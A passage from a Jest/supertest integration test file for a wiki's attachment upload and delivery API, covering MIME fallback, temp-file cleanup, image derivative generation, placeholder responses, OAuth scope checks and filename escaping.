          .attach('file', pngBuffer, { filename: 'pixel.png', contentType: 'image/jpeg' });

        expect(res.status).toBe(200);
        expect(res.body.attachment.fileFormat).toBe('image/jpeg');

        const Attachment = crowi.model('Attachment');
        const stored = await Attachment.findById(res.body.attachment._id);
        expect(stored?.fileFormat).toBe('image/jpeg');
      });

      // AC-4: an unknown extension, and a filename with no extension at all,
      // both stay application/octet-stream — the fallback never invents a
      // type it isn't confident about.
      it('leaves an unknown extension as application/octet-stream', async () => {
        const page = await createPageViaApi(accessToken, `${PATH_PREFIX}mime-fallback-unknown`, '# add');
        const res = await request(app)
          .post(`/api/pages/${page._id}/attachments`)
          .set(authHeaders(accessToken))
          .attach('file', Buffer.from('stub bytes'), { filename: 'archive.xyz', contentType: 'application/octet-stream' });

        expect(res.status).toBe(200);
        expect(res.body.attachment.fileFormat).toBe('application/octet-stream');

        const Attachment = crowi.model('Attachment');
        const stored = await Attachment.findById(res.body.attachment._id);
        expect(stored?.fileFormat).toBe('application/octet-stream');
      });

      it('leaves an extensionless filename as application/octet-stream', async () => {
        const page = await createPageViaApi(accessToken, `${PATH_PREFIX}mime-fallback-noext`, '# add');
        const res = await request(app)
          .post(`/api/pages/${page._id}/attachments`)
          .set(authHeaders(accessToken))
          .attach('file', Buffer.from('stub bytes'), { filename: 'README', contentType: 'application/octet-stream' });

        expect(res.status).toBe(200);
        expect(res.body.attachment.fileFormat).toBe('application/octet-stream');

        const Attachment = crowi.model('Attachment');
        const stored = await Attachment.findById(res.body.attachment._id);
        expect(stored?.fileFormat).toBe('application/octet-stream');
      });
    });

    describe('storage failure after the upload reached disk', () => {
      // `crowi.tmpDir` is one fixed directory shared by every jest worker, so
      // the no-leftover assertion only looks at a directory of its own.
      let originalTmpDir: string;
      let isolatedTmpDir: string;

      beforeEach(async () => {
        originalTmpDir = crowi.tmpDir;
        isolatedTmpDir = await fs.promises.mkdtemp(path.join(os.tmpdir(), 'crowi-add-attachment-tmpdir-'));
        crowi.tmpDir = isolatedTmpDir;
      });

      afterEach(async () => {
        crowi.tmpDir = originalTmpDir;
        await fs.promises.rm(isolatedTmpDir, { recursive: true, force: true });
      });

      it('returns 500 UPLOAD_FAILED and leaves no tmp file when Attachment.create fails', async () => {
        const page = await createPageViaApi(accessToken, `${PATH_PREFIX}create-fails`, '# add');
        const Attachment = crowi.model('Attachment');
        const createSpy = jest.spyOn(Attachment, 'create').mockRejectedValueOnce(new Error('simulated write failure'));
        let res: request.Response;
        try {
          res = await request(app)
            .post(`/api/pages/${page._id}/attachments`)
            .set(authHeaders(accessToken))
            .attach('file', pngBuffer, { filename: 'pixel.png', contentType: 'image/png' });
          expect(createSpy).toHaveBeenCalledTimes(1);
        } finally {
          createSpy.mockRestore();
        }

        expect(res.status).toBe(500);
        expect(res.body.error.code).toBe('UPLOAD_FAILED');
        expect(await Attachment.countDocuments({ page: new Types.ObjectId(page._id) })).toBe(0);

        // The tmp file is unlinked without being awaited; give it a moment.
        const deadline = Date.now() + 2000;
        while ((await fs.promises.readdir(isolatedTmpDir)).length > 0 && Date.now() < deadline) {
          await new Promise((resolve) => setTimeout(resolve, 20));
        }
        expect(await fs.promises.readdir(isolatedTmpDir)).toEqual([]);
      });

      it.each([
        ['the page attachment route', (pageId: string) => `/api/pages/${pageId}/attachments`],
        ['the editor upload route', () => '/api/attachments/upload'],
      ])('leaves no tmp file on %s when writing it fails partway', async (label, routeFor) => {
        const page = await createPageViaApi(accessToken, `${PATH_PREFIX}tmp-write-fails-${label.replace(/ /g, '-')}`, '# add');
        let writtenBeforeFailure: string[] = [];
        const streamSpy = jest.spyOn(File.prototype, 'stream').mockImplementation(() => {
          let pulls = 0;
          return new ReadableStream<Uint8Array<ArrayBuffer>>({
            async pull(controller) {
              pulls += 1;
              if (pulls === 1) return controller.enqueue(new Uint8Array(1024));
              while ((await fs.promises.readdir(isolatedTmpDir)).length === 0) await new Promise((resolve) => setImmediate(resolve));
              writtenBeforeFailure = await fs.promises.readdir(isolatedTmpDir);
              controller.error(new Error('simulated read failure'));
            },
          });
        });
        let res: request.Response;
        try {
          res = await request(app)
            .post(routeFor(page._id))
            .set(authHeaders(accessToken))
            .field('pageId', page._id)
            .attach('file', pngBuffer, { filename: 'pixel.png', contentType: 'image/png' });
        } finally {
          streamSpy.mockRestore();
        }

        expect(res.status).toBe(500);
        expect(writtenBeforeFailure).toHaveLength(1);
        expect(await fs.promises.readdir(isolatedTmpDir)).toEqual([]);
      });
    });

    describe('feature-image-derivative-optimization Phase 1 — display derivative generation', () => {
      it('calls the shared generator exactly once and persists a resized derivative for a large image', async () => {
        const page = await createPageViaApi(accessToken, `${PATH_PREFIX}derivative-resized`, '# add');
        const wideJpeg = await createWideJpeg();

        const spy = jest.spyOn(imageDisplayDerivative, 'generateDisplayDerivativeForUpload');
        const res = await request(app)
          .post(`/api/pages/${page._id}/attachments`)
          .set(authHeaders(accessToken))
          .attach('file', wideJpeg, { filename: 'wide.jpg', contentType: 'image/jpeg' });

        expect(res.status).toBe(200);
        expect(spy).toHaveBeenCalledTimes(1);

        const Attachment = crowi.model('Attachment');
        const stored = await Attachment.findById(res.body.attachment._id);
        expect(stored?.derivatives?.display?.mode).toBe('resized');
        expect(stored?.derivatives?.display?.format).toBe('image/jpeg');
      });

      it('still returns 200 (original-only) when derivative generation fails — the upload response is never blocked by a generation failure', async () => {
        const page = await createPageViaApi(accessToken, `${PATH_PREFIX}derivative-failed`, '# add');
        // A `Content-Type: image/png` file whose bytes are not a decodable
        // image at all — the generator re-validates via sharp rather than
        // trusting the claimed MIME, so this exercises a real decode
        // failure (mode: failed, reason: decode-error), not a mocked one.
        const garbage = Buffer.from('this is not a real png, just garbage bytes for the upload test');

        const res = await request(app)
          .post(`/api/pages/${page._id}/attachments`)
          .set(authHeaders(accessToken))
          .attach('file', garbage, { filename: 'not-a-png.png', contentType: 'image/png' });

        expect(res.status).toBe(200);
        expect(res.body.attachment).toBeDefined();

        const Attachment = crowi.model('Attachment');
        const stored = await Attachment.findById(res.body.attachment._id);
        expect(stored?.derivatives?.display?.mode).toBe('failed');
        expect(stored?.derivatives?.display?.reason).toBe('decode-error');
      });
    });
  });

  describe('GET /api/attachments/:id (raw stream)', () => {
    it('returns 401 without auth', async () => {
      const res = await request(app).get('/api/attachments/000000000000000000000000');
      expect(res.status).toBe(401);
    });

    it('serves the file-not-found placeholder for a non-existent attachment record', async () => {
      const res = await request(app).get('/api/attachments/000000000000000000000000').set(authHeaders(accessToken)).buffer(true).parse(bufferParser);

      expect(res.status).toBe(200);
      expect(res.headers['content-type']).toBe('image/png');
      const received = res.body as Buffer;
      expect(Buffer.isBuffer(received)).toBe(true);
      expect(received.equals(fileNotFoundImage)).toBe(true);
    });

    it('serves the placeholder when the backing file is missing (local ENOENT)', async () => {
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}enoent`, '# e');
      const upload = await request(app)
        .post(`/api/pages/${page._id}/attachments`)
        .set(authHeaders(accessToken))
        .attach('file', pngBuffer, { filename: 'pixel.png', contentType: 'image/png' });
      expect(upload.status).toBe(200);
      const id = upload.body.attachment._id;

      // Delete the backing object out from under the still-present record so
      // the local storage driver's `get()` throws `code: 'ENOENT'`.
      const Attachment = crowi.model('Attachment');
      const stored = await Attachment.findById(id);
      const driver = crowi.getPlugins().active.storage;
      if (!driver) throw new Error('storage driver missing in test env');
      await driver.delete(stored.filePath);

      const res = await request(app).get(`/api/attachments/${id}`).set(authHeaders(accessToken)).buffer(true).parse(bufferParser);

      expect(res.status).toBe(200);
      expect(res.headers['content-type']).toBe('image/png');
      const received = res.body as Buffer;
      expect(received.equals(fileNotFoundImage)).toBe(true);
    });

    it('serves the placeholder when the storage driver throws a NoSuchKey error (S3)', async () => {
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}nosuchkey`, '# s3');
      const upload = await request(app)
        .post(`/api/pages/${page._id}/attachments`)
        .set(authHeaders(accessToken))
        .attach('file', pngBuffer, { filename: 'pixel.png', contentType: 'image/png' });
      expect(upload.status).toBe(200);
      const id = upload.body.attachment._id;

      // Simulate the AWS SDK v3 missing-object shape: `name === 'NoSuchKey'`
      // with `$metadata.httpStatusCode === 404` and NO `code` property.
      //
      // `mockImplementation` (not `...Once`): the storage driver is a
      // process-shared singleton, so an in-flight fire-and-forget `get()`
      // from elsewhere could consume a single-shot mock before this request's
      // delivery `get()` runs — leaving the real driver to throw a non-missing
      // error and 500 the request (flaky under parallel load). Rejecting on
      // every call for the span of this test keeps the placeholder path
      // deterministic; `finally` restores the spy.
      const driver = crowi.getPlugins().active.storage;
      if (!driver) throw new Error('storage driver missing in test env');
      const getSpy = jest.spyOn(driver, 'openRead').mockImplementation(() => {
        const err = Object.assign(new Error('The specified key does not exist.'), {
          name: 'NoSuchKey',
          $metadata: { httpStatusCode: 404 },
        });
        return Promise.reject(err);
      });

      try {
        const res = await request(app).get(`/api/attachments/${id}`).set(authHeaders(accessToken)).buffer(true).parse(bufferParser);

        expect(res.status).toBe(200);
        expect(res.headers['content-type']).toBe('image/png');
        const received = res.body as Buffer;
        expect(received.equals(fileNotFoundImage)).toBe(true);
      } finally {
        getSpy.mockRestore();
      }
    });

    it('feature-storage-gcs AC-10: still streams via the Crowi proxy — never calls signedUrl or redirects — even when the active driver supports signedUrl', async () => {
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}signed-url-capable`, '# gcs-parity');
      const upload = await request(app)
        .post(`/api/pages/${page._id}/attachments`)
        .set(authHeaders(accessToken))
        .attach('file', pngBuffer, { filename: 'pixel.png', contentType: 'image/png' });
      expect(upload.status).toBe(200);
      const id = upload.body.attachment._id;

      // The active driver in the test env (local) has no `signedUrl`. Attach
      // one — like GCS/S3 would have — to prove the raw-stream route never
      // calls it and never redirects, regardless of driver capability
      // (`Attachment.fileUrl` / the attachment routes / `persistentUrl` are
      // unchanged by this feature; see spec §7 "V4 capability と現行 proxy
      // delivery").
      const driver = crowi.getPlugins().active.storage;
      if (!driver) throw new Error('storage driver missing in test env');
      const hadOwnSignedUrl = Object.hasOwn(driver, 'signedUrl');
      const originalSignedUrl = driver.signedUrl;
      const signedUrlSpy = jest.fn(async () => 'https://signed.example/should-never-be-used');
      driver.signedUrl = signedUrlSpy;

      try {
        const res = await request(app).get(`/api/attachments/${id}`).set(authHeaders(accessToken)).buffer(true).parse(bufferParser);

        expect(res.status).toBe(200);
        expect(res.headers.location).toBeUndefined();
        expect(res.headers['content-type']).toBe('image/png');
        const received = res.body as Buffer;
        expect(received.equals(pngBuffer)).toBe(true);
        expect(signedUrlSpy).not.toHaveBeenCalled();
      } finally {
        // Restore exactly to the pre-test shape rather than leaving the spy
        // (or a stray own `signedUrl: undefined`) behind on this
        // process-shared singleton driver, which could change
        // `'signedUrl' in driver` / `Object.hasOwn` results for later tests.
        if (hadOwnSignedUrl) driver.signedUrl = originalSignedUrl;
        else delete driver.signedUrl;
      }
    });

    it('reads no Revision and only the requesting User to serve a file', async () => {
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}delivery-reads`, '# reads');
      const upload = await request(app)
        .post(`/api/pages/${page._id}/attachments`)
        .set(authHeaders(accessToken))
        .attach('file', pngBuffer, { filename: 'pixel.png', contentType: 'image/png' });
      expect(upload.status).toBe(200);
      await crowi.drainSideEffects();

      const queries = captureQueries();
      try {
        const res = await request(app).get(`/api/attachments/${upload.body.attachment._id}`).set(authHeaders(accessToken)).buffer(true).parse(bufferParser);
        expect((res.body as Buffer).equals(pngBuffer)).toBe(true);
        const reads = (model: string) => queries.records.filter((record) => record.model === model).length;
        expect({ Revision: reads('Revision'), User: reads('User'), Page: reads('Page') }).toEqual({ Revision: 0, User: 1, Page: 1 });
      } finally {
        queries.restore();
      }
    });

    describe('serves the placeholder when the caller lacks grant on the page', () => {
      it('P-1 のmetadata / usage / raw・original・download streamの認可と応答維持', async () => {
        const page = await createPageViaApi(accessToken, `${PATH_PREFIX}grant-fail`, '# secret', 4 /* GRANT_OWNER */);
        const upload = await request(app)
          .post(`/api/pages/${page._id}/attachments`)
          .set(authHeaders(accessToken))
          .attach('file', pngBuffer, { filename: 'pixel.png', contentType: 'image/png' });
        expect(upload.status).toBe(200);
        const id = upload.body.attachment._id;

        const res = await request(app).get(`/api/attachments/${id}`).set(authHeaders(otherAccessToken)).buffer(true).parse(bufferParser);
        expect(res.status).toBe(200);
        expect(res.headers['content-type']).toBe('image/png');
        expect((res.body as Buffer).equals(fileNotFoundImage)).toBe(true);
      });
    });

    describe('streams the uploaded bytes back', () => {
      it('P-1 のmetadata / usage / raw・original・download streamの認可と応答維持', async () => {
        const page = await createPageViaApi(accessToken, `${PATH_PREFIX}stream`, '# st');
        const upload = await request(app)
          .post(`/api/pages/${page._id}/attachments`)
          .set(authHeaders(accessToken))
          .attach('file', pngBuffer, { filename: 'pixel.png', contentType: 'image/png' });
        expect(upload.status).toBe(200);

        const id = upload.body.attachment._id;
        const res = await request(app)
          .get(`/api/attachments/${id}`)
          .set(authHeaders(accessToken))
          .buffer(true)
          .parse((response, callback) => {
            const chunks: Buffer[] = [];
            response.on('data', (chunk: Buffer) => chunks.push(chunk));
            response.on('end', () => callback(null, Buffer.concat(chunks)));
            response.on('error', (err) => callback(err, Buffer.alloc(0)));
          });

        expect(res.status).toBe(200);
        expect(res.headers['content-type']).toBe('image/png');
        // supertest's custom parser returns a Buffer in res.body
        const received = res.body as Buffer;
        expect(Buffer.isBuffer(received)).toBe(true);
        expect(received.equals(pngBuffer)).toBe(true);
      });
    });

    describe('feature-image-derivative-optimization Phase 2 — display-priority delivery', () => {
      it('serves the display derivative bytes with a MIME Content-Type when derivatives.display.mode is "resized" (display priority, §9 step 3)', async () => {
        const page = await createPageViaApi(accessToken, `${PATH_PREFIX}display-priority`, '# dp');
        const wideJpeg = await createWideJpeg();
        const upload = await request(app)
          .post(`/api/pages/${page._id}/attachments`)
          .set(authHeaders(accessToken))
          .attach('file', wideJpeg, { filename: 'wide.jpg', contentType: 'image/jpeg' });
        expect(upload.status).toBe(200);
        const id = upload.body.attachment._id;

        const Attachment = crowi.model('Attachment');
        const stored = await Attachment.findById(id);
        expect(stored?.derivatives?.display?.mode).toBe('resized');
        const derivativeFilePath = stored?.derivatives?.display?.filePath as string;

        const driver = crowi.getPlugins().active.storage;
        if (!driver) throw new Error('storage driver missing in test env');
        const derivativeStream = await driver.get(derivativeFilePath);
        const derivativeChunks: Buffer[] = [];
        for await (const chunk of derivativeStream) derivativeChunks.push(chunk as Buffer);
        const derivativeBytes = Buffer.concat(derivativeChunks);

        const res = await request(app).get(`/api/attachments/${id}`).set(authHeaders(accessToken)).buffer(true).parse(bufferParser);

        expect(res.status).toBe(200);
        // A valid MIME string ('image/jpeg'), NOT the sharp decoder identifier ('jpeg') — §6/AC1.
        expect(res.headers['content-type']).toBe('image/jpeg');
        expect(res.headers['content-type']).not.toBe('jpeg');
        const received = res.body as Buffer;
        expect(received.equals(derivativeBytes)).toBe(true);
        // ...and genuinely NOT the original bytes — proves this actually served the resized derivative.
        expect(received.equals(wideJpeg)).toBe(false);
      });

      it('falls back to original when derivatives.display was evaluated but classified "failed" (decode-error) — the display branch is skipped entirely', async () => {
        const page = await createPageViaApi(accessToken, `${PATH_PREFIX}display-fallback-failed`, '# ff');
        const garbage = Buffer.from('this is not a real png, just garbage bytes for the delivery test');
        const upload = await request(app)
          .post(`/api/pages/${page._id}/attachments`)
          .set(authHeaders(accessToken))
          .attach('file', garbage, { filename: 'not-a-png.png', contentType: 'image/png' });
        expect(upload.status).toBe(200);
        const id = upload.body.attachment._id;

        const Attachment = crowi.model('Attachment');
        const stored = await Attachment.findById(id);
        expect(stored?.derivatives?.display?.mode).toBe('failed');

        const res = await request(app).get(`/api/attachments/${id}`).set(authHeaders(accessToken)).buffer(true).parse(bufferParser);

        expect(res.status).toBe(200);
        expect(res.headers['content-type']).toBe('image/png');
        const received = res.body as Buffer;
        expect(received.equals(garbage)).toBe(true);
      });

      it('falls back to original when derivatives.display.mode is "resized" but the derivative object is missing from storage — a cache miss, not a 500/placeholder (§9 step 4)', async () => {
        const page = await createPageViaApi(accessToken, `${PATH_PREFIX}display-fallback-missing`, '# fm');
        const wideJpeg = await createWideJpeg();
        const upload = await request(app)
          .post(`/api/pages/${page._id}/attachments`)
          .set(authHeaders(accessToken))
          .attach('file', wideJpeg, { filename: 'wide.jpg', contentType: 'image/jpeg' });
        expect(upload.status).toBe(200);
        const id = upload.body.attachment._id;

        const Attachment = crowi.model('Attachment');
        const stored = await Attachment.findById(id);
        expect(stored?.derivatives?.display?.mode).toBe('resized');
        const derivativeFilePath = stored?.derivatives?.display?.filePath as string;

        // Delete the derivative OBJECT directly through the driver while
        // leaving `derivatives.display` (mode: resized, filePath set)
        // untouched on the Attachment row — exactly the "metadata says
        // resized but the object is gone" cache-miss the fallback exists
        // for (spec §7 end / §9 step 4).
        const driver = crowi.getPlugins().active.storage;
        if (!driver) throw new Error('storage driver missing in test env');
        await driver.delete(derivativeFilePath);

        const res = await request(app).get(`/api/attachments/${id}`).set(authHeaders(accessToken)).buffer(true).parse(bufferParser);

        expect(res.status).toBe(200);
        expect(res.headers['content-type']).toBe('image/jpeg');
        const received = res.body as Buffer;
        expect(received.equals(wideJpeg)).toBe(true);
      });

      it('falls back to original when the display derivative get() rejects with a NoSuchKey-shaped error (S3), not just local ENOENT', async () => {
        const page = await createPageViaApi(accessToken, `${PATH_PREFIX}display-fallback-nosuchkey`, '# fn');
        const wideJpeg = await createWideJpeg();
        const upload = await request(app)
          .post(`/api/pages/${page._id}/attachments`)
          .set(authHeaders(accessToken))
          .attach('file', wideJpeg, { filename: 'wide.jpg', contentType: 'image/jpeg' });
        expect(upload.status).toBe(200);
        const id = upload.body.attachment._id;

        const Attachment = crowi.model('Attachment');
        const stored = await Attachment.findById(id);
        expect(stored?.derivatives?.display?.mode).toBe('resized');
        const derivativeFilePath = stored?.derivatives?.display?.filePath as string;

        // Reject ONLY the derivative key so original delivery (the fallback
        // under test) still resolves through the REAL driver — `get` is
        // otherwise delegated to the original implementation.
        const driver = crowi.getPlugins().active.storage;
        if (!driver) throw new Error('storage driver missing in test env');
        const originalGet = driver.openRead!.bind(driver);
        const getSpy = jest.spyOn(driver, 'openRead').mockImplementation((key: string) => {
          if (key === derivativeFilePath) {
            const err = Object.assign(new Error('The specified key does not exist.'), {
              name: 'NoSuchKey',
              $metadata: { httpStatusCode: 404 },
            });
            return Promise.reject(err);
          }
          return originalGet(key);
        });

        try {
          const res = await request(app).get(`/api/attachments/${id}`).set(authHeaders(accessToken)).buffer(true).parse(bufferParser);
          expect(res.status).toBe(200);
          expect(res.headers['content-type']).toBe('image/jpeg');
          const received = res.body as Buffer;
          expect(received.equals(wideJpeg)).toBe(true);
        } finally {
          getSpy.mockRestore();
        }
      });

      it('requires attachments:read on GET /attachments/:id', async () => {
        const page = await createPageViaApi(accessToken, `${PATH_PREFIX}scope-by-id`, '# scope');
        const upload = await request(app)
          .post(`/api/pages/${page._id}/attachments`)
          .set(authHeaders(accessToken))
          .attach('file', pngBuffer, { filename: 'pixel.png', contentType: 'image/png' });
        expect(upload.status).toBe(200);
        const id = upload.body.attachment._id;
        const tokenWith = (scope: 'pages:read' | 'attachments:read') =>
          createJwtUtil(crowi).signOauthAccessToken({ apiCredentialVersion: 1, user: { _id: userId } as never, scopes: [scope], clientId: 'crowi-cli' });

        for (const target of [id, '000000000000000000000000']) {
          const refused = await request(app)
            .get(`/api/attachments/${target}`)
            .set(authHeaders(tokenWith('pages:read')));
          expect(refused.status).toBe(403);
          expect(refused.body.error.code).toBe('INSUFFICIENT_SCOPE');
        }
        const head = await request(app)
          .head(`/api/attachments/${id}`)
          .set(authHeaders(tokenWith('pages:read')));
        expect(head.status).toBe(403);
        const res = await request(app)
          .get(`/api/attachments/${id}`)
          .set(authHeaders(tokenWith('attachments:read')))
          .buffer(true)
          .parse(bufferParser);
        expect(res.status).toBe(200);
        expect((res.body as Buffer).equals(pngBuffer)).toBe(true);
      });

      it('web session header and cookie still stream, DELETE with attachments:write still passes', async () => {
        const page = await createPageViaApi(accessToken, `${PATH_PREFIX}scope-session`, '# session');
        const upload = await request(app)
          .post(`/api/pages/${page._id}/attachments`)
          .set(authHeaders(accessToken))
          .attach('file', pngBuffer, { filename: 'pixel.png', contentType: 'image/png' });
        const id = upload.body.attachment._id;

        for (const headers of [authHeaders(accessToken), cookieHeaders(accessToken)]) {
          expect((await request(app).get(`/api/attachments/${id}`).set(headers)).status).toBe(200);
          expect((await request(app).head(`/api/attachments/${id}`).set(headers)).status).toBe(200);
        }
        const writer = createJwtUtil(crowi).signOauthAccessToken({
          apiCredentialVersion: 1,
          user: { _id: userId } as never,
          scopes: ['attachments:write'],
          clientId: 'crowi-cli',
        });
        expect((await request(app).delete(`/api/attachments/${id}`).set(authHeaders(writer))).status).toBe(200);
      });
    });
  });

  describe('GET /api/attachments/:id/original (raw stream, always original — feature-image-derivative-optimization Phase 2)', () => {
    it('returns 401 without auth', async () => {
      const res = await request(app).get('/api/attachments/000000000000000000000000/original');
      expect(res.status).toBe(401);
    });

    it('serves the file-not-found placeholder for a non-existent attachment record', async () => {
      const res = await request(app).get('/api/attachments/000000000000000000000000/original').set(authHeaders(accessToken)).buffer(true).parse(bufferParser);

      expect(res.status).toBe(200);
      expect(res.headers['content-type']).toBe('image/png');
      const received = res.body as Buffer;
      expect(received.equals(fileNotFoundImage)).toBe(true);
    });

    describe('serves the placeholder when the caller lacks grant on the page', () => {
      it('P-1 のmetadata / usage / raw・original・download streamの認可と応答維持', async () => {
        const page = await createPageViaApi(accessToken, `${PATH_PREFIX}original-grant-fail`, '# secret', 4 /* GRANT_OWNER */);
        const upload = await request(app)
          .post(`/api/pages/${page._id}/attachments`)
          .set(authHeaders(accessToken))
          .attach('file', pngBuffer, { filename: 'pixel.png', contentType: 'image/png' });
        expect(upload.status).toBe(200);
        const id = upload.body.attachment._id;

        const res = await request(app).get(`/api/attachments/${id}/original`).set(authHeaders(otherAccessToken)).buffer(true).parse(bufferParser);
        expect(res.status).toBe(200);
        expect(res.headers['content-type']).toBe('image/png');
        expect((res.body as Buffer).equals(fileNotFoundImage)).toBe(true);
      });
    });

    it('decides each image request on the current authorization, so a later request sees a revoked grant', async () => {
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}original-grant-revoked`, '# shared');
      const upload = await request(app)
        .post(`/api/pages/${page._id}/attachments`)
        .set(authHeaders(accessToken))
        .attach('file', pngBuffer, { filename: 'pixel.png', contentType: 'image/png' });
      expect(upload.status).toBe(200);
      const id = upload.body.attachment._id;
      const fetchOriginal = () => request(app).get(`/api/attachments/${id}/original`).set(authHeaders(otherAccessToken)).buffer(true).parse(bufferParser);

      expect((await fetchOriginal()).body.equals(fileNotFoundImage)).toBe(false);
      await crowi.model('Page').updateOne({ _id: page._id }, { $set: { grant: 4 /* GRANT_OWNER */ } });
      expect((await fetchOriginal()).body.equals(fileNotFoundImage)).toBe(true);
    });

    it('serves the placeholder when the backing original file is missing (local ENOENT)', async () => {
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}original-enoent`, '# oe');
      const upload = await request(app)
        .post(`/api/pages/${page._id}/attachments`)
        .set(authHeaders(accessToken))
        .attach('file', pngBuffer, { filename: 'pixel.png', contentType: 'image/png' });
      expect(upload.status).toBe(200);
      const id = upload.body.attachment._id;

      const Attachment = crowi.model('Attachment');
      const stored = await Attachment.findById(id);
      const driver = crowi.getPlugins().active.storage;
      if (!driver) throw new Error('storage driver missing in test env');
      await driver.delete(stored.filePath);

      const res = await request(app).get(`/api/attachments/${id}/original`).set(authHeaders(accessToken)).buffer(true).parse(bufferParser);

      expect(res.status).toBe(200);
      expect(res.headers['content-type']).toBe('image/png');
      const received = res.body as Buffer;
      expect(received.equals(fileNotFoundImage)).toBe(true);
    });

    it('always returns the ORIGINAL bytes, even when a "resized" display derivative exists — never reads derivatives.display/mode/reason', async () => {
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}original-ignores-display`, '# oid');
      const wideJpeg = await createWideJpeg();
      const upload = await request(app)
        .post(`/api/pages/${page._id}/attachments`)
        .set(authHeaders(accessToken))
        .attach('file', wideJpeg, { filename: 'wide.jpg', contentType: 'image/jpeg' });
      expect(upload.status).toBe(200);
      const id = upload.body.attachment._id;

      const Attachment = crowi.model('Attachment');
      const stored = await Attachment.findById(id);
      expect(stored?.derivatives?.display?.mode).toBe('resized');

      const res = await request(app).get(`/api/attachments/${id}/original`).set(authHeaders(accessToken)).buffer(true).parse(bufferParser);

      expect(res.status).toBe(200);
      expect(res.headers['content-type']).toBe('image/jpeg');
      const received = res.body as Buffer;
      expect(received.equals(wideJpeg)).toBe(true);
    });

    it('Content-Disposition is inline with originalName, same as /attachments/:id', async () => {
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}original-disposition`, '# od');
      const upload = await request(app)
        .post(`/api/pages/${page._id}/attachments`)
        .set(authHeaders(accessToken))
        .attach('file', pngBuffer, { filename: 'my pixel.png', contentType: 'image/png' });
      expect(upload.status).toBe(200);
      const id = upload.body.attachment._id;

      const res = await request(app).get(`/api/attachments/${id}/original`).set(authHeaders(accessToken));
      expect(res.status).toBe(200);
      expect(res.headers['content-disposition']).toBe(`inline; filename*=UTF-8''${encodeURIComponent('my pixel.png')}`);
    });

    it('percent-escapes the characters RFC 8187 reserves in the filename, on both delivery routes', async () => {
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}original-name-escaping`, '# name');
      const upload = await request(app)
        .post(`/api/pages/${page._id}/attachments`)
        .set(authHeaders(accessToken))
        .attach('file', pngBuffer, { filename: 'plain.png', contentType: 'image/png' });
      const id = upload.body.attachment._id;
      await crowi.model('Attachment').updateOne({ _id: id }, { $set: { originalName: "it's (1)*.png" } });

      for (const suffix of ['', '/original']) {
        const res = await request(app).get(`/api/attachments/${id}${suffix}`).set(authHeaders(accessToken));
        expect(res.status).toBe(200);
        expect(res.headers['content-disposition']).toBe(`inline; filename*=UTF-8''it%27s%20%281%29%2A.png`);
      }
    });

    it('403 INSUFFICIENT_SCOPE for a pages:read-only OAuth token (requires attachments:read explicitly, §3)', async () => {
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}original-scope-insufficient`, '# scope');
      const upload = await request(app)
        .post(`/api/pages/${page._id}/attachments`)
        .set(authHeaders(accessToken))
        .attach('file', pngBuffer, { filename: 'pixel.png', contentType: 'image/png' });
      expect(upload.status).toBe(200);
      const id = upload.body.attachment._id;

      const scoped = await createTestUser({ name: 'Attach Scope Read', username: 'attachOriginalScopeRead', email: 'attach-original-scope-read@example.com' });
      const oauthToken = createJwtUtil(crowi).signOauthAccessToken({
        apiCredentialVersion: 1,
        user: scoped.user,
        scopes: ['pages:read'],
        clientId: 'crowi-cli',
      });

      const res = await request(app).get(`/api/attachments/${id}/original`).set(authHeaders(oauthToken));
      expect(res.status).toBe(403);
      expect(res.body.error.code).toBe('INSUFFICIENT_SCOPE');
    });

    it('200 for an attachments:read-scoped OAuth token', async () => {
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}original-scope-sufficient`, '# scope-ok');
      const upload = await request(app)
        .post(`/api/pages/${page._id}/attachments`)
        .set(authHeaders(accessToken))
        .attach('file', pngBuffer, { filename: 'pixel.png', contentType: 'image/png' });
      expect(upload.status).toBe(200);
      const id = upload.body.attachment._id;

      const scoped = await createTestUser({ name: 'Attach Scope Ok', username: 'attachOriginalScopeOk', email: 'attach-original-scope-ok@example.com' });
      const oauthToken = createJwtUtil(crowi).signOauthAccessToken({
        apiCredentialVersion: 1,
        user: scoped.user,
        scopes: ['attachments:read'],
        clientId: 'crowi-cli',
      });

      const res = await request(app).get(`/api/attachments/${id}/original`).set(authHeaders(oauthToken)).buffer(true).parse(bufferParser);
      expect(res.status).toBe(200);
      expect((res.body as Buffer).equals(pngBuffer)).toBe(true);
    });

    it('200 for a web-session token (ALL_SCOPES) — unaffected by the new scope requirement', async () => {
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}original-scope-web`, '# scope-web');
      const upload = await request(app)
        .post(`/api/pages/${page._id}/attachments`)
        .set(authHeaders(accessToken))
        .attach('file', pngBuffer, { filename: 'pixel.png', contentType: 'image/png' });
      expect(upload.status).toBe(200);
      const id = upload.body.attachment._id;

      const res = await request(app).get(`/api/attachments/${id}/original`).set(authHeaders(accessToken)).buffer(true).parse(bufferParser);
      expect(res.status).toBe(200);
      expect((res.body as Buffer).equals(pngBuffer)).toBe(true);
    });
  });

  /**
   * The strict delivery route. `/attachments/:id` and `/original` answer a
   * missing record or a missing stored object with `200 image/png` — the
   * `file-not-found.png` placeholder — so an embedded `<img>` degrades
   * gracefully. A client extracting bytes cannot tell that apart from a real
   * file, so this route never substitutes it: every assertion below about a
   * 404 is really "the caller cannot be handed the placeholder by mistake".
   */
  describe('GET /api/attachments/:id/download (raw stream, strict — never the placeholder)', () => {
    /** Upload `pngBuffer` to a fresh page and return the attachment id. */
    const seedAttachment = async (slug: string, filename = 'pixel.png', grant?: number): Promise<string> => {
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}${slug}`, '# dl', grant);
      const upload = await request(app)
        .post(`/api/pages/${page._id}/attachments`)
        .set(authHeaders(accessToken))
        .attach('file', pngBuffer, { filename, contentType: 'image/png' });
      expect(upload.status).toBe(200);
      return upload.body.attachment._id;
    };

    it('returns 401 without auth', async () => {
      const res = await request(app).get('/api/attachments/000000000000000000000000/download');
      expect(res.status).toBe(401);
    });

    it('404 ATTACHMENT_NOT_FOUND — not the placeholder — for a non-existent record', async () => {
      const res = await request(app).get('/api/attachments/000000000000000000000000/download').set(authHeaders(accessToken));

      expect(res.status).toBe(404);
